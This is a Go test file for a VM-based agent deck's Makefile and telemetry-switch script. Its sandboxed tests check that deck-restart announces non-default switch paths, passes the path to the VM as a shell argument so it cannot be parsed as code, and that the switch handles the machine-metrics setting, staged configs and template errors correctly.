// not the Makefile's own default prints one line naming the switch before it runs it, and a run on the default
// prints no such line.
//
// The runs are the sandbox's, as every deck-restart test of this package: the fake limactl runs the VM's command on
// this machine, and the switch is a script the test writes at the path the variable names, so no run reaches the
// machine's installed switch, the real deck or a VM. The default's path is the installed copy, which the machine the
// tests run on may hold, so that run's fake limactl is in capture mode and runs nothing. Every run takes -s: make
// echoes each recipe line, and deck-restart's own switch line names the switch, so the notice could not be told from
// make's echo of that line in a run that echoed it.
func TestMakeDeckRestartSaysWhichTelemetrySwitchItRuns(t *testing.T) {
	// deckTelemetrySwitchNoticeSource is what the notice says of the value: it comes from outside the Makefile.
	const deckTelemetrySwitchNoticeSource = "not from the Makefile"

	t.Parallel()

	cases := []struct {
		name string
		// deliver puts the switch's path where the case takes it from and returns make's arguments.
		deliver func(t *testing.T, sb *sandbox, env map[string]string) []string
		// defaultValue says the run takes the Makefile's own default, the installed copy: a path the machine the
		// tests run on may hold.
		defaultValue bool
		// wantNotices is how many lines naming the switch the run prints: one for a value from outside the
		// Makefile, none for the default.
		wantNotices int
		// wantSwitchRuns is how many times the switch itself runs, which the default's capture-mode run cannot.
		wantSwitchRuns int
		// why says what the case pins, for the failure messages.
		why string
	}{
		{
			name: "the value is in make's environment",
			deliver: func(t *testing.T, sb *sandbox, env map[string]string) []string {
				t.Helper()

				env[telemetrySwitchMakeVar] = sb.writeNoticeTelemetrySwitch(t)

				return []string{"deck-restart"}
			},
			wantNotices:    1,
			wantSwitchRuns: 1,
			why:            "an exported DECK_TELEMETRY_SWITCH is a value the maintainer did not write in the Makefile, and it changes which program runs as the VM user, so the run says which switch it runs before it runs it",
		},
		{
			name: "the value is on make's command line",
			deliver: func(t *testing.T, sb *sandbox, env map[string]string) []string {
				t.Helper()

				// The command line alone: baseEnv's own DECK_TELEMETRY_SWITCH would otherwise be the value make reads,
				// and a value in the environment is what the case above pins (issue #769).
				delete(env, telemetrySwitchMakeVar)

				return []string{telemetrySwitchMakeVar + "=" + sb.writeNoticeTelemetrySwitch(t), "deck-restart"}
			},
			wantNotices:    1,
			wantSwitchRuns: 1,
			why:            "a value on make's command line overrides the Makefile's default too, and a maintainer reading the run has to see which switch those words named",
		},
		{
			name: "the value is the Makefile's own default",
			deliver: func(t *testing.T, sb *sandbox, env map[string]string) []string {
				t.Helper()

				// The default is the installed, root-owned copy of dev/telemetry-switch.sh in the VM, and the machine
				// the tests run on may hold it: capture mode has the fake limactl record the call and run nothing, so
				// the run still reaches the switch step and runs no switch of this machine
				// (TestMakeVMMachineMetrics reaches the installed machine-metrics script the same way).
				delete(env, telemetrySwitchMakeVar)
				env["SHIFT2EU_TEST_LIMA_CAPTURE"] = filepath.Join(sb.root, "lima-capture")

				return []string{"deck-restart"}
			},
			defaultValue: true,
			wantNotices:  0,
			why:          "the Makefile's own default is the switch the maintainer expects, so saying which switch runs would be noise on every deck-restart",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()

			sb := newSandbox(t)
			sb.useFakeSystemctl(t)

			env := sb.baseEnv()
			env["PATH"] = sb.binDir + ":/usr/local/bin:/usr/bin:/bin"

			wantSwitch := sb.telemetrySwitchPath()

			if tc.defaultValue {
				def, ok := makeVariable(readRepoFile(t, makefilePath), telemetrySwitchMakeVar)
				if !ok {
					t.Fatalf("%s declares no %s, so this case pins no default at all (issue #769)", makefilePath, telemetrySwitchMakeVar)
				}

				wantSwitch = def
			}

			args := tc.deliver(t, sb, env)

			stdout, stderr, err := runMake(t, append([]string{"-s"}, args...), env)
			if err != nil {
				t.Fatalf("make -s %s: %v\nstdout: %s\nstderr: %s", strings.Join(args, " "), err, stdout, stderr)
			}

			log := sb.argvLogText(t)

			// The recipe reached the switch step and was handed the path the case put there: without that the counts
			// below would pin the notice of a run that never got as far as the switch (issue #769).
			if !slices.ContainsFunc(invocations(log, "limactl"), func(call []string) bool {
				return slices.Contains(call, wantSwitch)
			}) {
				t.Errorf("make -s %s ran no limactl call naming the switch %q, so the recipe never reached the step that runs it (issue #769)\nargv log:\n%s",
					strings.Join(args, " "), wantSwitch, log)
			}

			if runs := len(invocations(log, "telemetry-switch")); runs != tc.wantSwitchRuns {
				t.Errorf("make -s %s ran the switch %s names %d time(s), want %d (issue #769)\nargv log:\n%s",
					strings.Join(args, " "), telemetrySwitchMakeVar, runs, tc.wantSwitchRuns, log)
			}

			streams := []struct {
				name string
				text string
			}{
				{name: "stdout", text: stdout},
				{name: "stderr", text: stderr},
			}

			var notices []string

			for _, stream := range streams {
				for _, line := range strings.Split(stream.text, "\n") {
					if strings.Contains(line, wantSwitch) {
						notices = append(notices, stream.name+": "+line)
					}
				}
			}

			if len(notices) != tc.wantNotices {
				t.Errorf("make -s %s printed %d line(s) naming the switch %q, want %d: %s (issue #769)\nthe lines naming it:\n%s",
					strings.Join(args, " "), len(notices), wantSwitch, tc.wantNotices, tc.why, strings.Join(notices, "\n"))
			}

			// The notice names where the value came from, not a comparison with the default: an exported value equal
			// to the default's path prints it too, and "not the Makefile default" would then be false (the AI
			// review of PR #782).
			for _, notice := range notices {
				if !strings.Contains(notice, deckTelemetrySwitchNoticeSource) {
					t.Errorf("make -s %s printed the notice %q, want it to say %q: the line fires on the value's origin, which may hold the default's own path (issue #769)",
						strings.Join(args, " "), notice, deckTelemetrySwitchNoticeSource)
				}
			}

			// And the line comes before the switch runs: the switch prints its own marker on both streams, so the
			// stream the notice went to holds the marker too, and two lines' places in one stream are their order in
			// the run (issue #769).
			for _, stream := range streams {
				ranAt := lineIndexOf(stream.text, deckTelemetrySwitchRanMarker)
				if ranAt < 0 {
					continue
				}

				if noticeAt := lineIndexOf(stream.text, wantSwitch); noticeAt >= 0 && noticeAt > ranAt {
					t.Errorf("make -s %s printed the line naming the switch %q on %s at line %d, after the switch's own output at line %d: the notice has to come before the switch runs, or a maintainer reads which program ran once it already did (issue #769)\n%s:\n%s",
						strings.Join(args, " "), wantSwitch, stream.name, noticeAt, ranAt, stream.name, stream.text)
				}
			}
		})
	}
}

// lineIndexOf returns the 0-based place of the line of output that holds want, and -1 when no line does: two lines'
// places in the same output are their order in it, which is what a notice printed before the switch ran has to show
// (issue #769).
func lineIndexOf(output, want string) int {
	at := strings.Index(output, want)
	if at < 0 {
		return -1
	}

	return strings.Count(output[:at], "\n")
}

// firstShellCall returns where in a Makefile's text the first $(shell ...) of a line that is no comment starts, and
// -1 when the file runs none. A commented mention runs nothing, and the Makefile's header explains the rule in
// three of them, so a check that matched the text alone would refuse a file whose first real call comes much later
// (issue #766's audit).
func firstShellCall(body string) int {
	offset := 0

	for _, line := range strings.SplitAfter(body, "\n") {
		if !strings.HasPrefix(strings.TrimLeft(line, " \t"), "#") {
			if at := strings.Index(line, "$(shell"); at >= 0 {
				return offset + at
			}
		}

		offset += len(line)
	}

	return -1
}

// lineOf returns the 1-based number of the line that holds the byte at, for a message that names where the first
// $(shell ...) is (issue #766's audit).
func lineOf(body string, at int) int {
	return strings.Count(body[:min(at, len(body))], "\n") + 1
}

// lineAt returns the text of the line that holds the byte at, for the same message.
func lineAt(body string, at int) string {
	start := strings.LastIndex(body[:min(at, len(body))], "\n") + 1

	rest := body[start:]
	if end := strings.Index(rest, "\n"); end >= 0 {
		return rest[:end]
	}

	return rest
}

// TestMakeDeckRestartSwitchesTelemetryBeforeTheRestart pins the other half of decision 4: make deck-restart is
// what applies a new key file or its removal, so its recipe runs the switch in the VM before it restarts the
// daemon (and so every agent, which must not keep an old OTEL_* environment). The recipe reaches the switch through
// the DECK_TELEMETRY_SWITCH variable alone, whose default is the installed copy: a path written into the recipe itself
// would be a path no test can point inside its sandbox (issue #766). The value reaches the VM as data, never as code:
// the recipe hands it to the VM's sh as the positional argument the sh -c script runs as "$$1", so a value the
// check lets through is one word of the script's argument list and never part of the text the VM's sh parses
// (issue #766's review and audit).
func TestMakeDeckRestartSwitchesTelemetryBeforeTheRestart(t *testing.T) {
	t.Parallel()

	body := readRepoFile(t, makefilePath)
	recipes := makeRecipes(t, body)

	recipe, ok := recipes["deck-restart"]
	if !ok {
		t.Fatalf("%s declares no deck-restart target, which PRD #646 decision 4 names as the step that applies the key file: %v", makefilePath, ok)
	}

	switchRef := "$(" + telemetrySwitchMakeVar + ")"

	if !strings.Contains(recipe, switchRef) {
		t.Fatalf("%s's deck-restart recipe runs no %s: the switch's path is the variable %s, whose default is the installed copy, so a test points it inside its sandbox instead of running whatever the machine it runs on has installed (PRD #646 decision 4, issue #766):\n%s",
			makefilePath, switchRef, telemetrySwitchMakeVar, recipe)
	}

	// The value is data the VM's sh reads, not text it parses: the sh -c script runs the path as the positional
	// argument "$$1", and the variable's expansion is one word of the argument list after the script, so no value
	// the check lets through can end the host shell's quoting (a ') or become a $(...), a backtick or a '"' the VM's
	// sh runs (issue #766's review and audit).
	script, after := deckRestartSwitchScript(t, recipe)

	if !strings.Contains(script, `"$$1"`) {
		t.Errorf("%s's deck-restart recipe hands the VM the script %q, which never runs the switch path as the positional argument \"$$1\": %s must reach the VM as an argument of sh -c, so the VM's sh reads it as one word and never as text it parses, and a value holding a quote or a command substitution is no code in the VM at all (issue #766's review and audit)",
			makefilePath, script, switchRef)
	}

	if strings.Contains(script, switchRef) {
		t.Errorf("%s's deck-restart recipe expands %s inside the sh -c script %q: the value is pasted into the shell text the VM parses, so a single quote breaks the host shell's quoting of that text and a $(...) or a backtick runs in the VM, whatever the Makefile's check allows - the path belongs after the script, as the argument \"$$1\" names (issue #766's review and audit)",
			makefilePath, switchRef, script)
	}

	if !strings.Contains(after, switchRef) {
		t.Errorf("%s's deck-restart recipe holds no %s after the sh -c script %q: the script runs \"$$1\", so the recipe must hand it the path as an argument that follows the script (and a word for $0 before it), or the VM's sh runs nothing (issue #766's review and audit):\n%s",
			makefilePath, switchRef, script, recipe)
	}

	if strings.Contains(recipe, otelcolInstalledSwitch) {
		t.Errorf("%s's deck-restart recipe names %s itself: the recipe runs the switch %s names, so the installed path lives in that variable's default alone and a test that points the variable elsewhere never runs the installed copy (issue #766):\n%s",
			makefilePath, otelcolInstalledSwitch, telemetrySwitchMakeVar, recipe)
	}

	if def, ok := makeVariable(body, telemetrySwitchMakeVar); !ok || def != otelcolInstalledSwitch {
		t.Errorf("%s's default of %s is %q (declared: %t), want %q: the VM runs the installed, root-owned copy of %s, whose header says why (PRD #646 decision 4, ADR 0053)",
			makefilePath, telemetrySwitchMakeVar, def, ok, otelcolInstalledSwitch, telemetrySwitchMakeVar)
	}

	restartAt := strings.Index(recipe, "restart dot-agent-deck.service")
	if restartAt < 0 {
		t.Fatalf("%s's deck-restart recipe no longer restarts dot-agent-deck.service, so it applies nothing to a running deck (issue #234):\n%s",
			makefilePath, recipe)
	}

	if switchAt := strings.Index(recipe, switchRef); switchAt > restartAt {
		t.Errorf("%s's deck-restart recipe runs the telemetry switch after it restarts dot-agent-deck.service: the daemon that comes back then keeps the old environment, and the agents it starts the same (PRD #646 decision 4):\n%s",
			makefilePath, recipe)
	}

	// The switch is best-effort: the restart is what applies a new key file, and a Collector that did not come up
	// must not keep the daemon from restarting - it would leave every agent on the environment the deck had before.
	switchLine := ""

	for _, line := range strings.Split(recipe, "\n") {
		if strings.Contains(line, switchRef) {
			switchLine = line

			break
		}
	}

	if switchLine == "" {
		t.Fatalf("%s's deck-restart recipe runs no %s: it must run the switch before it restarts dot-agent-deck.service (PRD #646 decision 4, issue #766):\n%s",
			makefilePath, switchRef, recipe)
	}

	if !strings.Contains(switchLine, "||") || !strings.Contains(switchLine, "echo") || !strings.Contains(switchLine, ">&2") {
		t.Errorf("%s's deck-restart recipe calls the telemetry switch in %q, a line that does not carry on from a failed switch (`|| ... echo ... >&2`): a run whose Collector does not come up exits non-zero, and the recipe then stops before it restarts dot-agent-deck.service, so every agent keeps the environment the deck had before (PRD #646 decision 4):\n%s",
			makefilePath, strings.TrimSpace(switchLine), recipe)
	}
}

// deckRestartSwitchScript returns the script text of the sh -c the deck-restart recipe hands the VM, and what the
// recipe holds after it on that line: the script is the single-quoted text after `sh -c `, and what follows its
// closing quote is where the recipe names the words the script reads as $0 and "$$1". A script that held a single
// quote would end there, which is why the recipe may not paste a value into it (issue #766's review and audit).
func deckRestartSwitchScript(t *testing.T, recipe string) (script, after string) {
	t.Helper()

	const opening = "sh -c '"

	for _, line := range strings.Split(recipe, "\n") {
		at := strings.Index(line, opening)
		if at < 0 {
			continue
		}

		rest := line[at+len(opening):]

		end := strings.Index(rest, "'")
		if end < 0 {
			t.Fatalf("the deck-restart recipe opens %q at %q without closing it, so no whole script reaches the VM (issue #766):\n%s",
				opening, strings.TrimSpace(line), recipe)
		}

		return rest[:end], rest[end:]
	}

	t.Fatalf("the deck-restart recipe hands the VM no %q at all, so it runs no switch of its own (PRD #646 decision 4, issue #766):\n%s",
		opening, recipe)

	return "", ""
}

// TestDeckRestartSwitchScriptTellsTheScriptFromItsArguments pins the reading the checks above rest on, with two
// recipes: one that hands the script its path as an argument (the shape the recipe must have), and one that pasted
// the path into the script (the shape it must not). The helper has to tell them apart, or the checks would pin the
// wrong half of the recipe and let a path pasted into the shell text the VM parses pass them (issue #766's review
// and audit).
func TestDeckRestartSwitchScriptTellsTheScriptFromItsArguments(t *testing.T) {
	t.Parallel()

	const switchRef = "$(" + telemetrySwitchMakeVar + ")"

	cases := []struct {
		name string
		// recipe is the line make hands the shell, in the shape makeRecipes returns it.
		recipe string
		// wantScript is what the helper must read as the script, and wantSwitchAfter says whether the switch's
		// expansion is where the script's arguments are.
		wantScript      string
		wantSwitchAfter bool
	}{
		{
			name:            "the path is the script's argument",
			recipe:          "\tsh -c 'if [ -x \"$$1\" ]; then \"$$1\"; fi' sh \"$(DECK_TELEMETRY_SWITCH)\" || echo no >&2\n",
			wantScript:      `if [ -x "$$1" ]; then "$$1"; fi`,
			wantSwitchAfter: true,
		},
		{
			name:       "the path is pasted into the script",
			recipe:     "\tsh -c 'if [ -x \"$(DECK_TELEMETRY_SWITCH)\" ]; then \"$(DECK_TELEMETRY_SWITCH)\"; fi'\n",
			wantScript: `if [ -x "$(DECK_TELEMETRY_SWITCH)" ]; then "$(DECK_TELEMETRY_SWITCH)"; fi`,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()

			script, after := deckRestartSwitchScript(t, tc.recipe)

			if script != tc.wantScript {
				t.Errorf("deckRestartSwitchScript reads %q as the script %q, want %q: the checks of the deck-restart recipe rest on that reading, and one that read another part of the line would pin nothing (issue #766's review and audit)",
					strings.TrimSpace(tc.recipe), script, tc.wantScript)
			}

			if got := strings.Contains(after, switchRef); got != tc.wantSwitchAfter {
				t.Errorf("deckRestartSwitchScript reads %q as what follows the script of %q, where %s is named: %t, want %t - a helper that did not tell the script from its arguments would let a path pasted into the VM's shell text pass the checks (issue #766's review and audit)",
					after, strings.TrimSpace(tc.recipe), switchRef, got, tc.wantSwitchAfter)
			}
		})
	}
}

// TestLimaProvisioningSwitchesTelemetryWithTheInstalledSwitch pins the provisioning half of decision 4: the
// user-mode step that writes the daemon's drop-ins runs the installed switch, so a VM created or re-provisioned
// with a key file in place exports without a further step, and one without it writes no drop-in.
func TestLimaProvisioningSwitchesTelemetryWithTheInstalledSwitch(t *testing.T) {
	t.Parallel()

	template := readRepoFile(t, limaTemplateRepoPath)

	for _, script := range provisionScripts(t, template) {
		if script.mode != "user" {
			continue
		}

		if strings.Contains(script.text(), otelcolInstalledSwitch) {
			return
		}
	}

	t.Errorf("%s has no user-mode provisioning step that runs %s: provisioning writes the daemon's drop-ins, so it is the other writer of decision 4, and it runs the installed copy, never the workspace's dev/telemetry-switch.sh",
		limaTemplateRepoPath, otelcolInstalledSwitch)
}

// TestTelemetrySwitchHonoursTheMachineMetricsSetting pins the switch's half of PRD #646 milestone 3 (PR #768):
// the switch is the other reader of the machine-metrics setting, and on the key-file path it renders the live
// configuration from the template per the setting before it validates anything - so a VM whose machine metrics are
// off keeps them off at the next switch run, and a VM that never recorded a setting gets them, the default - and
// it enables go-build-cache-size.timer only while the setting is on and disables it when it is off. On the
// no-key path it never enables the timer.
func TestTelemetrySwitchHonoursTheMachineMetricsSetting(t *testing.T) {
	t.Parallel()

	cases := []struct {
		name string
		// setting is the machine-metrics setting file's content; a case that names none leaves it missing, which
		// means on.
		setting string
		// keyFile says whether the run sees the Collector's key file.
		keyFile bool
		// hostmetrics says whether the live configuration the run installs keeps the machine metrics.
		hostmetrics bool
		// timerVerb is what the run has to ask the user manager about go-build-cache-size.timer; empty says the
		// run may not enable it at all.
		timerVerb string
		why       string
	}{
		{
			name:        "the setting is off",
			setting:     "off\n",
			keyFile:     true,
			hostmetrics: false,
			timerVerb:   "disable",
			why:         "the switch is the other reader of the setting: with `off` it installs the configuration without the hostmetrics receiver, so the machine metrics stay off across a deck-restart and a re-provision, and the timer stays stopped",
		},
		{
			name:        "no setting file: the machine metrics are on",
			keyFile:     true,
			hostmetrics: true,
			timerVerb:   "enable",
			why:         "a missing setting is the default, on: the switch installs the template as it is and keeps the timer enabled, or a VM that never ran make vm-machine-metrics would lose its machine metrics at its next switch run",
		},
		{
			name:        "the setting is on",
			setting:     "on\n",
			keyFile:     true,
			hostmetrics: true,
			timerVerb:   "enable",
			why:         "the recorded `on` is the default too, and a switch run must keep it: the configuration keeps the receiver and the timer stays enabled",
		},
		{
			name:    "the key file is gone and the setting is off",
			setting: "off\n",
			why:     "without the key file the switch stops the Collector and removes the drop-in as it always did, and it starts no timer for telemetry that forwards nothing",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()

			h := newTelemetrySwitchHarness(t)

			if tc.setting != "" {
				writeFileMode(t, h.machineMetricsSetting, []byte(tc.setting), 0o644)
			}

			if tc.keyFile {
				writeFileMode(t, h.keyFile, []byte(telemetryKeyFileMarker+"\n"), 0o640)
			}

			stdout, stderr, err := h.run(t)
			if err != nil {
				t.Fatalf("dev/telemetry-switch.sh exited non-zero with the machine-metrics setting %q: %v. %s (PR #768, PRD #646 M3)\nstdout: %s\nstderr: %s",
					tc.setting, err, tc.why, stdout, stderr)
			}

			calls := telemetryRecordedCalls(t, h.callLog(t))
			systemctl := h.systemctlCalls(t)

			if tc.keyFile {
				// The live configuration is the template rendered per the setting, and nothing else of it changed.
				body, readErr := os.ReadFile(h.otelcolConfig)
				if readErr != nil {
					t.Fatalf("dev/telemetry-switch.sh installed no configuration at %s although the key file is there: %v (PR #768, PRD #646 M3)",
						h.otelcolConfig, readErr)
				}

				live, decodeErr := otelcolDecode(string(body))
				if decodeErr != nil {
					t.Fatalf("dev/telemetry-switch.sh installed no configuration the tests can read at %s: %v. %s (PR #768, PRD #646 M3)\n%s",
						h.otelcolConfig, decodeErr, tc.why, string(body))
				}

				want := machineMetricsRenderedConfig(t, readRepoFile(t, otelcolConfigPath), tc.hostmetrics)

				if diff := cmp.Diff(want, live); diff != "" {
					t.Errorf("dev/telemetry-switch.sh installed the configuration (-want +got):\n%s\n%s\nThe switch renders the live configuration from the template per the machine-metrics setting, and `off` removes hostmetrics from service.pipelines.metrics.receivers alone: no other pipeline, receiver, processor or exporter may change (PR #768, PRD #646 M3)",
						diff, tc.why)
				}

				// The rendered configuration is validated before the unit is restarted, as the switch always did.
				validateAt := telemetryCollectorValidatedAt(calls, h.otelcolConfig)
				if validateAt < 0 {
					t.Errorf("dev/telemetry-switch.sh ran no `%s validate --config %s` (or a temporary file beside it) although the key file is there, so the configuration it rendered is never checked before systemd runs it (PR #768, PRD #646 M3)\nrecorded calls: %v",
						h.otelcolBin, h.otelcolConfig, calls)
				} else if restartAt := telemetryCollectorRestartedAt(calls); restartAt >= 0 && validateAt > restartAt {
					t.Errorf("dev/telemetry-switch.sh validates the rendered configuration after it restarted the unit (the validate ran at call %d, the restart at call %d): a configuration the Collector refuses is then found only after systemd started it on that configuration (PR #768, PRD #646 M3)\nrecorded calls: %v",
						validateAt, restartAt, calls)
				}

				// Everything else the switch does stays as it was: the drop-in that points the deck at the local
				// Collector, and the per-run resource collector enabled and restarted after otelcol.
				if _, statErr := os.Stat(h.dropin); statErr != nil {
					t.Errorf("dev/telemetry-switch.sh wrote no %s although the key file is there: the machine-metrics setting must change nothing about the deck's telemetry (PR #768, PRD #646 M3): %v",
						h.dropin, statErr)
				}

				collectorCalls := telemetryDeckCollectorUserCalls(systemctl)

				for _, verb := range []string{"enable", "restart"} {
					if !telemetryDeckCollectorCalled(collectorCalls, verb) {
						t.Errorf("dev/telemetry-switch.sh ran no `systemctl --user %s %s` although the key file is there: the setting is the machine metrics', and the per-run resource collector keeps running whatever it says (PR #768, PRD #646 M3)\nsystemctl calls: %v",
							verb, telemetryDeckCollectorUnit, systemctl)
					}
				}
			}

			// The timer follows the setting: disabled when the machine metrics are off, enabled (and kept enabled)
			// otherwise. On the no-key path the switch never enables it.
			timerCalls := machineMetricsTimerCalls(calls)

			switch {
			case tc.timerVerb != "":
				if !machineMetricsTimerCalled(timerCalls, tc.timerVerb) {
					t.Errorf("dev/telemetry-switch.sh ran no `systemctl --user %s --now %s` with the machine-metrics setting %q: %s (PR #768, PRD #646 M3)\nsystemctl calls: %v",
						tc.timerVerb, otelcolGoBuildCacheTimerUnit, tc.setting, tc.why, systemctl)
				}
			case machineMetricsTimerCalled(timerCalls, "enable"):
				t.Errorf("dev/telemetry-switch.sh enabled %s although the key file is gone: %s (PR #768, PRD #646 M3)\nsystemctl calls: %v",
					otelcolGoBuildCacheTimerUnit, tc.why, systemctl)
			}

			if strings.Contains(stdout+stderr, telemetryKeyFileMarker) {
				t.Errorf("dev/telemetry-switch.sh's output holds the key file's content: it only tests that the file exists (CLAUDE.md rule 3, PRD #646 decision 5)")
			}
		})
	}
}

// TestTelemetrySwitchLeavesAnotherWritersStagedConfig pins the telemetry switch's half of the staging the two
// scripts share (PR #768, PRD #646 M3, fix round F2): the live configuration is rendered into a file under a unique
// name in its own folder and moved into place only once validate accepts it, so a file another writer staged at the
// fixed `<live config>.new` name - a make vm-machine-metrics that overlaps a make deck-restart - is never validated
// as this run's configuration and never moved into place. The switch succeeds with its own render, and the planted
// file stays where it is, byte for byte: a fixed name is one two runs share, and the slower run would move the
// other's unvalidated file into place.
func TestTelemetrySwitchLeavesAnotherWritersStagedConfig(t *testing.T) {
	t.Parallel()

	h := newTelemetrySwitchHarness(t)
	writeFileMode(t, h.machineMetricsSetting, []byte("off\n"), 0o644)
	writeFileMode(t, h.keyFile, []byte(telemetryKeyFileMarker+"\n"), 0o640)

	planted := machineMetricsStagedPlant + "config=off\n"
	writeFileMode(t, h.otelcolConfig+".new", []byte(planted), 0o644)

	stdout, stderr, err := h.run(t)
	if err != nil {
		t.Fatalf("dev/telemetry-switch.sh exited non-zero with another writer's %s.new in place: %v (PR #768, PRD #646 M3, fix round F2)\nstdout: %s\nstderr: %s",
			h.otelcolConfig, err, stdout, stderr)
	}

	if got := fileContent(t, h.otelcolConfig+".new"); got != planted {
		t.Errorf("dev/telemetry-switch.sh left %q at %s.new, want the planted content byte for byte: that file is another writer's, staged under the fixed name two overlapping runs share, and a switch that installs at that name overwrites it or validates and moves it into place as its own (PR #768, PRD #646 M3, fix round F2)\nwas:\n%s\nis now:\n%s",
			got, h.otelcolConfig, planted, got)
	}

	live := machineMetricsLiveConfig(t, h.otelcolConfig, "the switch installs its render of the template for the setting off")

	if diff := cmp.Diff(machineMetricsRenderedConfig(t, readRepoFile(t, otelcolConfigPath), false), live); diff != "" {
		t.Errorf("dev/telemetry-switch.sh's live configuration (-want +got):\n%s\nThe switch installs the render it validated, never another writer's staged file (PR #768, PRD #646 M3, fix round F2)",
			diff)
	}

	if calls := telemetryRecordedCalls(t, h.callLog(t)); telemetryCollectorValidatedAt(calls, h.otelcolConfig) < 0 {
		t.Errorf("dev/telemetry-switch.sh ran no `%s validate --config ...` on a file in %s's folder although the key file is there: the staged configuration is what the Collector has to accept before it is moved into place (PR #768, PRD #646 M3)\nrecorded calls: %v",
			h.otelcolBin, filepath.Dir(h.otelcolConfig), calls)
	}
}

// TestTelemetrySwitchRefusesATemplateWithoutTheMachineMetricsLine pins the switch's half of the render that is no
// copy it would install anyway (PR #768, PRD #646 M3): with the setting off it renders the live configuration from the
// template, and a template without the metrics pipeline's `"receivers": ["otlp", "hostmetrics"],` - the one line
// `off` rewrites - makes that render fail. The switch then stops the Collector and takes telemetry off as it does on
// every failure that would leave nothing on the loopback: it exits 1, says which template it could not render, removes
// an earlier run's drop-in, installs no configuration (the live one stays byte for byte), runs no validate and no
// restart, and starts no timer. A switch that installed the template anyway would record a setting it did not apply
// and send the machine metrics the maintainer turned off.
func TestTelemetrySwitchRefusesATemplateWithoutTheMachineMetricsLine(t *testing.T) {
	t.Parallel()

	h := newTelemetrySwitchHarness(t)
	writeFileMode(t, h.machineMetricsSetting, []byte("off\n"), 0o644)
	writeFileMode(t, h.keyFile, []byte(telemetryKeyFileMarker+"\n"), 0o640)
	writeFileMode(t, h.otelcolTemplate, []byte(machineMetricsTemplateWithoutTheReceiversLine(t, readRepoFile(t, otelcolConfigPath))), 0o644)
	// An earlier run's drop-in, which the failure has to remove: a drop-in left behind points the deck and every agent
	// at a Collector this run does not run.
	writeFileMode(t, h.dropin, []byte(telemetryDropinService+"\n"), 0o644)

	before := fileContent(t, h.otelcolConfig)

	stdout, stderr, err := h.run(t)

	if got := exitStatus(t, err); got != 1 {
		t.Errorf("dev/telemetry-switch.sh exited %d on a template without the line the render of the machine-metrics setting `off` rewrites, want 1: the switch cannot install the configuration the setting asks for, and a run that succeeded would leave the hostmetrics receiver in the live configuration while the setting says off (PR #768, PRD #646 M3)\nstdout: %s\nstderr: %s",
			got, stdout, stderr)
	}

	for _, want := range []struct{ fragment, why string }{
		{fragment: h.otelcolTemplate, why: "the template the switch could not render, so the maintainer fixes the file the VM reads"},
		{fragment: machineMetricsNoReceiversLine, why: "the line the render looked for, so the maintainer reads what the template has to hold"},
	} {
		if !strings.Contains(stdout+stderr, want.fragment) {
			t.Errorf("dev/telemetry-switch.sh's output does not name %q (%s): the run has to say which template could not be rendered and why (PR #768, PRD #646 M3)\nstdout: %s\nstderr: %s",
				want.fragment, want.why, stdout, stderr)
		}
	}

	// The render's failure line is the switch's own, not the machine-metrics script's: the two share the function, and a
	// line that says `machine-metrics:` sends a maintainer reading a make deck-restart to the wrong script, which is what
	// this run's line said before it took the caller's name (issue #771). A line found on stderr is required: one only
	// on stdout, or none, would otherwise skip the check (issue #777's comment, point 6).
	if line, ok := machineMetricsLineHolding(stderr, machineMetricsNoReceiversLine); !ok {
		t.Errorf("dev/telemetry-switch.sh's stderr holds no line naming %q: the render's failure line goes to stderr, prefixed with %q, so the maintainer reads which script failed and why (PR #768, PRD #646 M3, issue #771)\nstdout: %s\nstderr: %s",
			machineMetricsNoReceiversLine, telemetrySwitchLinePrefix, stdout, stderr)
	} else if !strings.HasPrefix(line, telemetrySwitchLinePrefix) {
		t.Errorf("dev/telemetry-switch.sh's render line reads %q, want it prefixed with %q: the render is both scripts' function, and the line that fails belongs to the one the maintainer ran (PR #768, PRD #646 M3, issue #771)\nstderr: %s",
			line, telemetrySwitchLinePrefix, stderr)
	}

	if got := fileContent(t, h.otelcolConfig); got != before {
		t.Errorf("dev/telemetry-switch.sh rewrote the live configuration although it rendered none: the previous state has to keep running byte for byte (PR #768, PRD #646 M3)\nwas:\n%s\nis now:\n%s",
			before, got)
	}

	if body, statErr := os.ReadFile(h.dropin); statErr == nil {
		t.Errorf("dev/telemetry-switch.sh left %s in place although it could not render the configuration: %q. The drop-in points the deck and every agent at a Collector this run does not run (PR #768, PRD #646 M3)",
			h.dropin, string(body))
	}

	calls := telemetryRecordedCalls(t, h.callLog(t))

	for _, call := range calls {
		if call.tool == telemetryCollectorBinName {
			t.Errorf("dev/telemetry-switch.sh ran `%s %v` although the render failed: there is no configuration to validate, so the Collector's binary runs nothing (PR #768, PRD #646 M3)\nrecorded calls: %v",
				call.tool, call.args, calls)
		}

		if call.tool != "systemctl" {
			continue
		}

		if slices.Contains(call.args, "restart") && slices.Contains(call.args, otelcolServiceUnit) {
			t.Errorf("dev/telemetry-switch.sh restarted %s although it rendered no configuration: systemd would then run the Collector on the configuration the run did not choose (PR #768, PRD #646 M3)\nrecorded calls: %v",
				otelcolServiceUnit, calls)
		}
	}

	if machineMetricsTimerCalled(machineMetricsTimerCalls(calls), "enable") {
		t.Errorf("dev/telemetry-switch.sh enabled %s although the machine metrics could not be turned off: the timer then keeps measuring a build cache whose point the maintainer asked to stop (PR #768, PRD #646 M3)\nrecorded calls: %v",
			otelcolGoBuildCacheTimerUnit, calls)
	}

	if strings.Contains(stdout+stderr, telemetryKeyFileMarker) {
		t.Errorf("dev/telemetry-switch.sh's output holds the key file's content: it only tests that the file exists (CLAUDE.md rule 3, PRD #646 decision 5)")
	}
}
